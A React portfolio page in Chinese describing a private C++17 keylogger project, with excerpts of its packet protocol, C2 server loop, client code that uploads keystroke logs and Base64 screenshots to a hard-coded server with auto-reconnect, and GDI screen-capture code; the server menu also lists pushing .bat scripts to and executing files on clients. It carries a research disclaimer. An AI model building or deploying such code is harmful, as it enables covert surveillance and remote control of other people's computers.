import { Fragment, useEffect, type ReactNode } from 'react'
import { Link } from 'react-router-dom'
import { m } from 'framer-motion'
import { ArrowLeft, Lock, ShieldAlert, Sun, Moon, MessageSquare } from 'lucide-react'
import { createLowlight } from 'lowlight'
import cpp from 'highlight.js/lib/languages/cpp'
import type { ElementContent, RootContent } from 'hast'
import { useTheme } from '@/hooks/useTheme'
import './KeyLoggerServer.css'

const lowlight = createLowlight({ cpp })

function renderHast(nodes: (RootContent | ElementContent)[], prefix = 'n'): ReactNode[] {
  return nodes.map((node, i) => {
    const key = `${prefix}-${i}`
    if (node.type === 'text') return <Fragment key={key}>{node.value}</Fragment>
    if (node.type === 'element') {
      const cls = Array.isArray(node.properties?.className)
        ? node.properties.className.join(' ')
        : undefined
      return (
        <span key={key} className={cls}>
          {renderHast(node.children, key)}
        </span>
      )
    }
    return null
  })
}

function CppCodeBlock({ code }: { code: string }) {
  const tree = lowlight.highlight('cpp', code)
  return (
    <pre className="kls-pre" tabIndex={0}>
      <code className="hljs language-cpp">{renderHast(tree.children)}</code>
    </pre>
  )
}

interface PacketSpec {
  type: string
  direction: string
  purpose: string
}

const PACKET_SPECS: PacketSpec[] = [
  {
    type: 'PT_ChatMessage',
    direction: 'Client ↔ Server',
    purpose: 'Client 定期回傳按鍵與視窗紀錄文字；Server 亦可反向傳送 .bat 指令腳本至所有已連線客戶端。',
  },
  {
    type: 'PT_FileFolderInformation',
    direction: 'Server ↔ Client',
    purpose: 'Server 指定路徑（如 D:）後發送查詢封包，Client 枚舉目錄並回傳資料夾與檔案清單。',
  },
  {
    type: 'PT_CurrFolder',
    direction: 'Server ↔ Client',
    purpose: '向 Client 請求並回報目前執行檔所在的絕對目錄路徑。',
  },
  {
    type: 'PT_OpenData',
    direction: 'Server → Client',
    purpose: 'Server 指定檔案路徑，要求 Client 端啟動或開啟對應檔案。',
  },
  {
    type: 'PT_BMPSize',
    direction: 'Client → Server',
    purpose: '預告即將傳輸的 BMP 截圖檔案大小，作為接收端緩衝預判依據。',
  },
  {
    type: 'PT_BMPFile',
    direction: 'Client → Server',
    purpose: '將 BMP 截圖經 Base64 編碼並以 5000 bytes 分塊傳送，避免單一封包超過上限。',
  },
  {
    type: 'PT_BMPSave',
    direction: 'Client → Server',
    purpose: '所有分塊傳送完畢後通知 Server 觸發 base64_decode，將二進位影像寫回對應 IP 資料夾。',
  },
]

interface CodeSection {
  index: string
  title: string
  file: string
  summary: string
  code: string
}

const CODE_SECTIONS: CodeSection[] = [
  {
    index: '01',
    title: '自訂二進位封包序列化與位元組序處理',
    file: 'PNet/PNet/PacketType.h · Packet.cpp',
    summary:
      '封包開頭固定保留 2-byte PacketType（uint16_t），透過 htons / ntohs 與 htonl / ntohl 轉換網路位元組序，並重載 operator<< / operator>> 實作 length-prefixed 字串串流與最大封包長度邊界檢查，防止越界讀取。',
    code: `// PacketType.h — 2-byte 封包類型標頭
enum PacketType : uint16_t {
    PT_Invalid,
    PT_ChatMessage,
    PT_FileFolderInformation,
    PT_CurrFolder,
    PT_OpenData,
    PT_BMPFile,
    PT_BMPSize,
    PT_BMPSave
};

// Packet.cpp — 網路位元組序與長度前綴序列化
void Packet::Append(const void* data, uint32_t size) {
    if ((buffer.size() + size) > PNet::g_MaxPacketSize)
        throw PacketException("Packet size exceeded max packet size.");
    buffer.insert(buffer.end(), (char*)data, (char*)data + size);
}

Packet& Packet::operator<<(const std::string& data) {
    *this << static_cast<uint32_t>(data.size()); // 內部自動 htonl()
    Append(data.data(), static_cast<uint32_t>(data.size()));
    return *this;
}

Packet& Packet::operator>>(std::string& data) {
    data.clear();
    uint32_t stringSize = 0;
    *this >> stringSize;                         // 內部自動 ntohl()
    if ((extractionOffset + stringSize) > buffer.size())
        throw PacketException("Extraction offset exceeded buffer size.");

    data.assign(&buffer[extractionOffset], stringSize);
    extractionOffset += stringSize;
    return *this;
}`,
  },
  {
    index: '02',
    title: 'Winsock2 伺服器初始化與一對多執行緒架構',
    file: 'PNet/Server/Source.cpp',
    summary:
      '初始化 Winsock API 並在 0.0.0.0:4790 建立 IPv4 TCP 監聽後，將互動式控制選單（runServer）與連線接受迴圈（AcceptConnections）拆分為獨立執行緒；每接受一台 Client 即透過 std::move 轉移 Socket 所有權至專屬 HandleClient 執行緒。',
    code: `// 1. 初始化 Winsock 並監聽 0.0.0.0:4790
if (Network::Initialize()) {
    socket_ = Socket(IPVersion::IPv4);
    if (socket_.Create() == PResult::P_Success &&
        socket_.Listen(IPEndpoint("0.0.0.0", 4790)) == PResult::P_Success) {

        // 分離控制介面與連線監聽執行緒
        std::thread runServerThread(&ChatServer::runServer, this);
        std::thread acceptConnectionsThread(&ChatServer::AcceptConnections, this);

        runServerThread.join();
        acceptConnectionsThread.join();
    }
    socket_.Close();
    Network::Shutdown();
}

// 2. 一對多連線接受與每連線獨立處理執行緒
void AcceptConnections() {
    std::vector<std::thread> clientThreads;
    while (true) {
        Socket newConnection;
        if (socket_.Accept(newConnection) == PResult::P_Success) {
            connectedClients.push_back(newConnection);
            clientThreads.emplace_back(
                &ChatServer::HandleClient, this, std::move(newConnection)
            );
        }
    }
}

void HandleClient(Socket clientSocket) {
    Packet packet;
    while (clientSocket.Recv(packet) == PResult::P_Success) {
        if (!ProcessPacket(clientSocket, packet))
            break;
    }
    clientSocket.Close();
}`,
  },
  {
    index: '03',
    title: '封包分派、來源 IP 識別與 Base64 分塊還原',
    file: 'PNet/Server/Source.cpp',
    summary:
      'ProcessPacket 透過 getpeername 取得對端 IPv4 位址，利用 std::filesystem 依 IP 建立 Serverlog/IP/<ip>/ 目錄；收到 PT_BMPFile 時累積至各 IP 對應的緩衝區，直到收到 PT_BMPSave 才一次性 base64_decode 並以 binary 模式寫入 .bmp 檔。',
    code: `bool ProcessPacket(Socket& clientSocket, Packet& packet) {
    sockaddr_in clientAddress{};
    int addrSize = sizeof(clientAddress);
    getpeername(clientSocket.GetHandle(),
                reinterpret_cast<sockaddr*>(&clientAddress), &addrSize);

    IPEndpoint endpoint(reinterpret_cast<sockaddr*>(&clientAddress));
    std::string clientIP = endpoint.GetIPString();
    std::string folderPath = "Serverlog/IP/" + clientIP + "/";

    switch (packet.GetPacketType()) {
    case PacketType::PT_ChatMessage: {
        std::string logContent;
        packet >> logContent;
        if (fs::create_directories(folderPath) || fs::exists(folderPath)) {
            std::ofstream out(firstFileNameMap[clientIP], std::ios::out | std::ios::trunc);
            out << "Received Chat Message: " << logContent << std::endl;
        }
        break;
    }
    case PacketType::PT_BMPFile: {
        std::string chunk;
        packet >> chunk;
        clientBase64Map[clientIP] += chunk; // 累積 Base64 分塊
        break;
    }
    case PacketType::PT_BMPSave: {
        std::string rawBmp = base64_decode(clientBase64Map[clientIP]);
        std::ofstream bmpFile(
            folderPath + processing.GetCurrentTimeString() + ".bmp",
            std::ios::out | std::ios::binary
        );
        bmpFile.write(rawBmp.c_str(), rawBmp.size());
        clientBase64Map[clientIP].clear();
        break;
    }
    }
    return true;
}`,
  },
  {
    index: '04',
    title: 'Client 斷線重連迴圈與互斥鎖保護分塊上傳',
    file: 'PNet/Client/Source.cpp',
    summary:
      'Client 啟動後持續嘗試連線至 Server，連線失敗時關閉 Handle 並等待 5 秒重連；連線建立後另開 ReceiveMessages 執行緒接收遠端命令，主迴圈以 std::unique_lock<std::mutex> 保護日誌檔案讀寫，並將 Base64 截圖切成 5000-byte chunks 分批送出。',
    code: `while (true) {
    if (socket.Create() == PResult::P_Success &&
        socket.Connect(IPEndpoint("10.10.0.1", 4790)) == PResult::P_Success) {

        std::thread receiveThread(&NetworkClient::ReceiveMessages, this);

        while (true) {
            // 透過 mutex 避免與背景紀錄執行緒同時讀寫 log.txt
            std::unique_lock<std::mutex> lock(fileMutex);
            std::string textData = processing.ReadFileContent("log.txt");
            lock.unlock();

            Packet textPacket(PacketType::PT_ChatMessage);
            textPacket << textData;
            socket.Send(textPacket);

            // 讀取 BMP 並以 5000-byte Base64 chunk 分段傳送
            std::ifstream bmpFile("screenshot.bmp", std::ios::in | std::ios::binary);
            if (bmpFile.is_open()) {
                std::string bmpData((std::istreambuf_iterator<char>(bmpFile)),
                                    std::istreambuf_iterator<char>());
                std::string b64 = base64_encode(
                    reinterpret_cast<const unsigned char*>(bmpData.c_str()),
                    bmpData.length()
                );

                for (const auto& chunk : splitIntoChunks(b64, 5000)) {
                    Packet bmpPacket(PacketType::PT_BMPFile);
                    bmpPacket << chunk;
                    socket.Send(bmpPacket);
                }
            }

            Packet savePacket(PacketType::PT_BMPSave);
            savePacket << "saveBMP";
            socket.Send(savePacket);
        }
        receiveThread.join();
    } else {
        socket.Close();
        std::this_thread::sleep_for(std::chrono::seconds(5)); // 5 秒後自動重連
    }
}`,
  },
  {
    index: '05',
    title: 'Win32 GDI 螢幕擷取與 BMP 二進位組裝',
    file: 'PNet/PNet/Screenshot.cpp',
    summary:
      '直接呼叫 Win32 GDI（GetDC、CreateCompatibleDC、BitBlt、GetDIBits）將桌面畫面拷貝至記憶體點陣圖，手動組裝 BITMAPFILEHEADER（0x4D42）與 BITMAPINFOHEADER 寫出標準 BMP 檔，並在結束時逐一釋放像素緩衝與 GDI Handle 避免記憶體／GDI 洩漏。',
    code: `void ScreenshotCapturer::CaptureAndSaveScreenshot() {
    HDC hdcScreen = GetDC(NULL);
    int width  = GetSystemMetrics(SM_CXSCREEN);
    int height = GetSystemMetrics(SM_CYSCREEN);

    HDC hdcMem = CreateCompatibleDC(hdcScreen);
    HBITMAP hBitmap = CreateCompatibleBitmap(hdcScreen, width, height);
    SelectObject(hdcMem, hBitmap);
    BitBlt(hdcMem, 0, 0, width, height, hdcScreen, 0, 0, SRCCOPY);

    BITMAP bmp{};
    GetObject(hBitmap, sizeof(BITMAP), &bmp);

    BITMAPFILEHEADER bmfHeader{};
    BITMAPINFOHEADER bi{};
    bmfHeader.bfType    = 0x4D42; // "BM"
    bmfHeader.bfOffBits = sizeof(BITMAPFILEHEADER) + sizeof(BITMAPINFOHEADER);
    bmfHeader.bfSize    = bmfHeader.bfOffBits + bmp.bmWidthBytes * bmp.bmHeight;

    bi.biSize        = sizeof(BITMAPINFOHEADER);
    bi.biWidth       = bmp.bmWidth;
    bi.biHeight      = bmp.bmHeight;
    bi.biPlanes      = 1;
    bi.biBitCount    = bmp.bmBitsPixel;
    bi.biCompression = BI_RGB;

    // 兩階段 GetDIBits：先取得影像緩衝區大小，再取出像素資料
    GetDIBits(hdcScreen, hBitmap, 0, height, NULL, (BITMAPINFO*)&bi, DIB_RGB_COLORS);
    BYTE* bits = new BYTE[bi.biSizeImage];
    GetDIBits(hdcScreen, hBitmap, 0, height, bits, (BITMAPINFO*)&bi, DIB_RGB_COLORS);

    std::ofstream ofs("screenshot.bmp", std::ios::out | std::ios::binary);
    ofs.write(reinterpret_cast<char*>(&bmfHeader), sizeof(BITMAPFILEHEADER));
    ofs.write(reinterpret_cast<char*>(&bi), sizeof(BITMAPINFOHEADER));
    ofs.write(reinterpret_cast<char*>(bits), bi.biSizeImage);

    // 釋放配置與 GDI 物件
    delete[] bits;
    DeleteObject(hBitmap);
    DeleteDC(hdcMem);
    ReleaseDC(NULL, hdcScreen);
}`,
  },
]

const SERVER_MENU_PREVIEW = `*********************************************
*   Successfully initialized Winsock API.   *
* Successfully created folders Serverlog/IP *
*   Successfully listening on port 4790.    *
*********************************************
* 1. View the list of connected clients     *
* 2. View the log messages                  *
* 3. Send a bat file to clients             *
* 4. View client folder list                *
* 5. View client's current folder location  *
* 6. Execute a file on the client           *
* 7. Shut down the server                   *
*********************************************
Please enter your choice:`

const SERVER_TREE_PREVIEW = `Serverlog/
├── Client.txt              # append 紀錄每次連線時間與來源 IP
└── IP/
    └── 10.10.0.1/
        ├── 10.10.0.1_2023-12-14_14-43-00.txt
        └── 2023-12-14_14-43-15.bmp`

export default function KeyLoggerServer() {
  const { theme, toggle } = useTheme()
  const goingTo = theme === 'dark' ? '淺色' : '深色'

  useEffect(() => {
    const prev = document.title
    document.title = 'KeyLogger-Server (C++17) | CORE PULSE'
    window.scrollTo({ top: 0, behavior: 'instant' as ScrollBehavior })
    return () => {
      document.title = prev
    }
  }, [])

  return (
    <div className="kls-page">
      <a
        href="#kls-main"
        className="skip-link"
        onClick={(e) => {
          e.preventDefault()
          document.getElementById('kls-main')?.focus({ preventScroll: true })
        }}
      >
        跳到主要內容
      </a>

      {/* ── Sticky Header ──────────────────────── */}
      <header className="kls-header">
        <div className="kls-header-inner">
          <div className="kls-header-left">
            <Link to="/#projects" className="kls-back-link">
              <ArrowLeft size={14} aria-hidden="true" />
              projects
            </Link>
            <span className="kls-crumb" aria-hidden="true">
              ~/projects/keylogger-server
            </span>
          </div>

          <div className="kls-header-right">
            <span className="kls-status-pill">
              <Lock size={12} aria-hidden="true" />
              private repo · c++17
            </span>
            <button
              type="button"
              onClick={toggle}
              className="kls-theme-btn"
              aria-label={`切換到${goingTo}模式`}
              title={`切換到${goingTo}模式`}
            >
              {theme === 'dark' ? <Sun size={16} /> : <Moon size={16} />}
            </button>
          </div>
        </div>
      </header>

      {/* ── Main Content ───────────────────────── */}
      <main id="kls-main" tabIndex={-1} className="kls-main skip-target">
        {/* Hero */}
        <m.section
          className="kls-hero"
          initial={{ opacity: 0 }}
          animate={{ opacity: 1 }}
          transition={{ duration: 0.45, ease: [0.22, 1, 0.36, 1] }}
        >
          <p className="path-label">projects/keylogger-server</p>
          <h1 className="kls-title">KeyLogger-Server</h1>
          <p className="kls-subtitle">
            Windows C++17 · Winsock2 TCP · Multi-Threaded Client-Server Architecture
          </p>
          <p className="kls-lead">
            使用 ISO C++17、Winsock2 與 Win32 API 實作的一對多 Windows Client-Server 通訊與監控系統。
            涵蓋自訂二進位封包序列化、網路位元組序處理、多執行緒連線分派、Base64 分塊影像傳輸與
            Win32 GDI 螢幕擷取。由於 GitHub 倉庫設為 Private，本頁整理架構設計與核心程式碼片段，作為
            C++ 系統與網路開發經驗的技術佐證。
          </p>

          <div className="kls-spec-grid">
            <div className="kls-spec-item">
              <span className="kls-spec-key">language</span>
              <span className="kls-spec-val">ISO C++17 (MSVC)</span>
            </div>
            <div className="kls-spec-item">
              <span className="kls-spec-key">transport</span>
              <span className="kls-spec-val">Winsock2 · TCP :4790</span>
            </div>
            <div className="kls-spec-item">
              <span className="kls-spec-key">concurrency</span>
              <span className="kls-spec-val">std::thread + mutex</span>
            </div>
            <div className="kls-spec-item">
              <span className="kls-spec-key">platform</span>
              <span className="kls-spec-val">Windows 7 / 10 / 11</span>
            </div>
          </div>

          <div className="kls-disclaimer" role="note">
            <ShieldAlert size={16} className="kls-disclaimer-icon" aria-hidden="true" />
            <span>
              <strong>研究與教育用途聲明：</strong>
              本專案為資訊安全與 Windows 底層通訊機制之研究實作，僅節錄網路協定、多執行緒管理與
              GDI 系統程式設計等關鍵程式碼供技術審查，不對外公開完整可執行專案。
            </span>
          </div>
        </m.section>

        {/* Architecture */}
        <section className="kls-section" aria-labelledby="arch-heading">
          <div className="kls-section-head">
            <p className="path-label">architecture</p>
            <h2 id="arch-heading" className="kls-h2">Server / Client 雙端架構</h2>
          </div>

          <div className="kls-arch-grid">
            <article className="kls-panel">
              <div className="kls-panel-head">
                <h3 className="kls-panel-title">I. Server 端（ChatServer）</h3>
                <span className="kls-panel-role">0.0.0.0:4790</span>
              </div>
              <ul className="kls-list">
                <li>
                  透過 <code className="kls-inline-code">PNet::Network::Initialize()</code> 初始化 Winsock2，
                  以 IPv4 TCP Socket（啟用 <code className="kls-inline-code">TCP_NoDelay</code>）同時處理多台 Client 連線。
                </li>
                <li>
                  主控選單與 <code className="kls-inline-code">AcceptConnections</code> 各自跑在獨立執行緒，避免 CLI 等待輸入阻塞新連線。
                </li>
                <li>
                  支援 7 項遠端控制指令：檢視連線清單、查閱紀錄、批次下發 <code className="kls-inline-code">.bat</code>、
                  列舉遠端目錄、查詢當前工作路徑、開啟指定檔案與關閉伺服器。
                </li>
                <li>
                  以 <code className="kls-inline-code">Serverlog/IP/&lt;IP&gt;/</code> 依來源位址自動建立歸檔目錄，保存文字紀錄與還原後的 BMP 截圖。
                </li>
              </ul>
            </article>

            <article className="kls-panel">
              <div className="kls-panel-head">
                <h3 className="kls-panel-title">II. Client 端（NetworkClient）</h3>
                <span className="kls-panel-role">auto-reconnect</span>
              </div>
              <ul className="kls-list">
                <li>
                  啟動後主動連線指定 Server IP 與 Port，若連線中斷或失敗會關閉 Socket 並每 5 秒自動重試。
                </li>
                <li>
                  獨立 <code className="kls-inline-code">ReceiveMessages</code> 執行緒持續監聽伺服器下發的查詢與操作封包。
                </li>
                <li>
                  背景執行緒收集按鍵、前景視窗標題與時間戳、滑鼠點擊事件，並以 Win32 GDI 定期擷取螢幕畫面。
                </li>
                <li>
                  共用日誌檔透過 <code className="kls-inline-code">std::mutex</code> 保護讀寫，BMP 影像轉 Base64 後以 5000-byte chunk 分段回傳。
                </li>
              </ul>
            </article>
          </div>

          <div className="kls-arch-grid">
            <div className="kls-term-box">
              <div className="kls-term-bar">
                <span>server console · menu</span>
                <span>port 4790</span>
              </div>
              <pre className="kls-pre" tabIndex={0}>
                <code>{SERVER_MENU_PREVIEW}</code>
              </pre>
            </div>

            <div className="kls-term-box">
              <div className="kls-term-bar">
                <span>serverlog · storage layout</span>
                <span>per-ip archive</span>
              </div>
              <pre className="kls-pre" tabIndex={0}>
                <code>{SERVER_TREE_PREVIEW}</code>
              </pre>
            </div>
          </div>
        </section>

        {/* Packet Protocol */}
        <section className="kls-section" aria-labelledby="protocol-heading">
          <div className="kls-section-head">
            <p className="path-label">protocol</p>
            <h2 id="protocol-heading" className="kls-h2">自訂封包協定（PacketType）</h2>
          </div>

          <div className="kls-table-scroll" tabIndex={0}>
            <table className="kls-table">
              <thead>
                <tr>
                  <th>PacketType</th>
                  <th>方向</th>
                  <th>用途與傳輸行為</th>
                </tr>
              </thead>
              <tbody>
                {PACKET_SPECS.map((spec) => (
                  <tr key={spec.type}>
                    <td className="kls-table-mono">{spec.type}</td>
                    <td className="kls-table-dir">{spec.direction}</td>
                    <td>{spec.purpose}</td>
                  </tr>
                ))}
              </tbody>
            </table>
          </div>
        </section>

        {/* Key C++ Code */}
        <section className="kls-section" aria-labelledby="code-heading">
          <div className="kls-section-head">
            <p className="path-label">key-code</p>
            <h2 id="code-heading" className="kls-h2">關鍵 C++17 程式碼解析</h2>
          </div>

          <div className="kls-code-list">
            {CODE_SECTIONS.map((item) => (
              <article key={item.index} className="kls-code-card">
                <div className="kls-code-meta">
                  <div className="kls-code-title-row">
                    <span className="kls-code-idx">{item.index}</span>
                    <h3 className="kls-code-title">{item.title}</h3>
                  </div>
                  <span className="kls-code-file">{item.file}</span>
                </div>
                <p className="kls-code-desc">{item.summary}</p>
                <CppCodeBlock code={item.code} />
              </article>
            ))}
          </div>
        </section>

        {/* Footer CTA */}
        <footer className="kls-footer-bar">
          <Link to="/#projects" className="btn-outline" style={{ padding: '10px 18px', fontSize: '0.8125rem' }}>
            <ArrowLeft size={14} aria-hidden="true" />
            返回 Projects 列表
          </Link>
          <Link to="/ask" className="btn-solid" style={{ padding: '10px 18px', fontSize: '0.8125rem' }}>
            <MessageSquare size={14} aria-hidden="true" />
            用 AI 深入詢問專案細節
          </Link>
        </footer>
      </main>
    </div>
  )
}
